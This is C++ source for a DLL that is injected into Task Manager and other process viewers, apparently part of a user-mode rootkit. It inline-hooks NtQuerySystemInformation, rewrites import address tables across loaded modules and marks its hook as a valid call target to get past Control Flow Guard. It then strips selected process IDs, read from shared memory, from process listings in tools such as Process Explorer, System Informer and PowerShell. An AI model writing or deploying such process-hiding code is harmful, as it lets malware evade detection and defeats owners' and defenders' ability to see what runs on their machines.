// dllmain.cpp — injected into Task Manager
#include "pch.h"
#include "shared.h"
#include <winternl.h>
#include <psapi.h>
#include <TlHelp32.h>
#include <Windows.h>

#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)



typedef NTSTATUS (WINAPI* PNtQuerySysInfo)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
typedef struct { ULONG_PTR Offset; ULONG_PTR Flags; } CFG_INFO;
typedef BOOL (WINAPI* PSetValidTargets)(HANDLE, PVOID, SIZE_T, ULONG, CFG_INFO*);



volatile DWORD g_hiddenPids[MAX_HIDDEN] = {};
volatile DWORD g_hiddenCount = 0;
PNtQuerySysInfo g_origNtQuerySys = nullptr;
BYTE* g_tramp = nullptr;



static void cfgAllow(void* addr) {
    auto fn = (PSetValidTargets)GetProcAddress(
        GetModuleHandleA("KernelBase.dll"), "SetProcessValidCallTargets");
    if (!fn) return;
    PVOID     page = (PVOID)((ULONG_PTR)addr & ~(ULONG_PTR)0xFFF);
    ULONG_PTR off  = ((ULONG_PTR)addr & 0xFFF) & ~(ULONG_PTR)0xF;
    CFG_INFO  t    = { off, 0x1 };
    fn(GetCurrentProcess(), page, 0x1000, 1, &t);
}



NTSTATUS WINAPI myHook(
    SYSTEM_INFORMATION_CLASS cls, PVOID buf, ULONG len, PULONG ret)
{
    NTSTATUS st = g_origNtQuerySys(cls, buf, len, ret);
    if (cls != SystemProcessInformation || st != STATUS_SUCCESS || !g_hiddenCount) return st;

    auto* cur = (SYSTEM_PROCESS_INFORMATION*)buf;
    while (cur->NextEntryOffset) {
        auto* nxt  = (SYSTEM_PROCESS_INFORMATION*)((BYTE*)cur + cur->NextEntryOffset);
        DWORD nPid = (DWORD)(ULONG_PTR)nxt->UniqueProcessId;
        bool hidden = false;
        for (DWORD i = 0; i < g_hiddenCount; i++)
            if (g_hiddenPids[i] == nPid) { hidden = true; break; }
        if (hidden)
            cur->NextEntryOffset = nxt->NextEntryOffset
                ? cur->NextEntryOffset + nxt->NextEntryOffset : 0;
        else
            cur = nxt;
    }
    return st;
}



static bool installHook() {
    auto* fn = (BYTE*)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");
    if (!fn) return false;
    DWORD sysNum = 0; bool found = false;
    for (int i = 0; i < 32; i++)
        if (fn[i] == 0xB8) { sysNum = *(DWORD*)(fn + i + 1); found = true; break; }
    if (!found) return false;

    g_tramp = (BYTE*)VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!g_tramp) return false;
    g_tramp[0]=0x4C; g_tramp[1]=0x8B; g_tramp[2]=0xD1;
    g_tramp[3]=0xB8; *(DWORD*)(g_tramp+4)=sysNum;
    g_tramp[8]=0x0F; g_tramp[9]=0x05; g_tramp[10]=0xC3;
    g_origNtQuerySys = (PNtQuerySysInfo)g_tramp;

    cfgAllow(g_tramp);
    cfgAllow((void*)myHook);

    DWORD old;
    VirtualProtect(fn, 12, PAGE_EXECUTE_READWRITE, &old);
    fn[0]=0x48; fn[1]=0xB8;
    *(uintptr_t*)(fn+2) = (uintptr_t)myHook;
    fn[10]=0xFF; fn[11]=0xE0;
    VirtualProtect(fn, 12, old, &old);
    FlushInstructionCache(GetCurrentProcess(), fn, 12);
    return true;
}


static bool readable(const void* p, SIZE_T n) {
    MEMORY_BASIC_INFORMATION m{};
    if (!VirtualQuery(p, &m, sizeof(m))) return false;
    if (m.State != MEM_COMMIT) return false;
    if (m.Protect & (PAGE_NOACCESS | PAGE_GUARD)) return false;
    return (ULONG_PTR)p + n <= (ULONG_PTR)m.BaseAddress + m.RegionSize;
}

static void patchIAT(HMODULE hm) {
    auto* base = (BYTE*)hm;
    if (!readable(base, sizeof(IMAGE_DOS_HEADER))) return;
    auto* dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;
    auto* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    if (!readable(nt, sizeof(IMAGE_NT_HEADERS))) return;
    if (nt->Signature != IMAGE_NT_SIGNATURE) return;
    DWORD irva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (!irva) return;

    ULONG_PTR knownAddr = (ULONG_PTR)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

    for (auto* d = (IMAGE_IMPORT_DESCRIPTOR*)(base + irva);
         readable(d, sizeof(*d)) && d->Characteristics; ++d) {
        if (!d->Name) continue;
        if (_stricmp((char*)(base + d->Name), "ntdll.dll") != 0) continue;
        auto* iat = (IMAGE_THUNK_DATA*)(base + d->FirstThunk);
        if (d->OriginalFirstThunk) {
            auto* orig = (IMAGE_THUNK_DATA*)(base + d->OriginalFirstThunk);
            for (; readable(orig, sizeof(*orig)) &&
                   !(orig->u1.Ordinal & IMAGE_ORDINAL_FLAG) && orig->u1.AddressOfData;
                 ++orig, ++iat) {
                auto* fn = (IMAGE_IMPORT_BY_NAME*)(base + orig->u1.AddressOfData);
                if (!readable(fn, sizeof(IMAGE_IMPORT_BY_NAME))) continue;
                if (strcmp((char*)fn->Name, "NtQuerySystemInformation") != 0) continue;
                DWORD old;
                VirtualProtect(&iat->u1.Function, sizeof(ULONG_PTR), PAGE_READWRITE, &old);
                iat->u1.Function = (ULONG_PTR)myHook;
                VirtualProtect(&iat->u1.Function, sizeof(ULONG_PTR), old, &old);
                break;
            }
        } else if (knownAddr) {
            for (; readable(iat, sizeof(*iat)) && iat->u1.Function; ++iat) {
                if (iat->u1.Function != knownAddr) continue;
                DWORD old;
                VirtualProtect(&iat->u1.Function, sizeof(ULONG_PTR), PAGE_READWRITE, &old);
                iat->u1.Function = (ULONG_PTR)myHook;
                VirtualProtect(&iat->u1.Function, sizeof(ULONG_PTR), old, &old);
                break;
            }
        }
        break;
    }
}

static void patchAllIATs() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, GetCurrentProcessId());
    if (snap == INVALID_HANDLE_VALUE) return;
    MODULEENTRY32 me{}; me.dwSize = sizeof(me);
    if (Module32First(snap, &me))
        do { patchIAT(me.hModule); } while (Module32Next(snap, &me));
    CloseHandle(snap);
}



DWORD WINAPI threadMain(HMODULE) {
    char myPath[MAX_PATH] = {};
    GetModuleFileNameA(nullptr, myPath, MAX_PATH);
    CharUpperA(myPath);
    static const char* viewers[] = {
        "TASKMGR.EXE", "PROCEXP.EXE", "PROCEXP64.EXE",
        "PROCESSHACKER.EXE", "SYSTEMINFORMER.EXE",
        "POWERSHELL.EXE", "PWSH.EXE", nullptr
    };
    bool isViewer = false;
    for (int i = 0; viewers[i]; i++)
        if (strstr(myPath, viewers[i])) { isViewer = true; break; }
    DWORD myPid = GetCurrentProcessId();

    if (isViewer) {
        installHook();
        patchAllIATs();
    }

    while (true) {
        Sleep(300);
        HANDLE hm = OpenFileMappingA(FILE_MAP_READ, FALSE, SHARED_MEM_NAME);
        if (!hm) continue;
        auto* p = (HideMeState*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, sizeof(HideMeState));
        if (p) {
            if (isViewer) {
                DWORD cnt = (p->hiddenCount < MAX_HIDDEN) ? p->hiddenCount : MAX_HIDDEN;
                for (DWORD i = 0; i < cnt; i++) g_hiddenPids[i] = p->hiddenPids[i];
                g_hiddenCount = cnt;
            }

            UnmapViewOfFile(p);
        }
        CloseHandle(hm);
    }
}

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH)
        CloseHandle(CreateThread(nullptr, 0, (LPTHREAD_START_ROUTINE)threadMain, hMod, 0, nullptr));
    return TRUE;
}
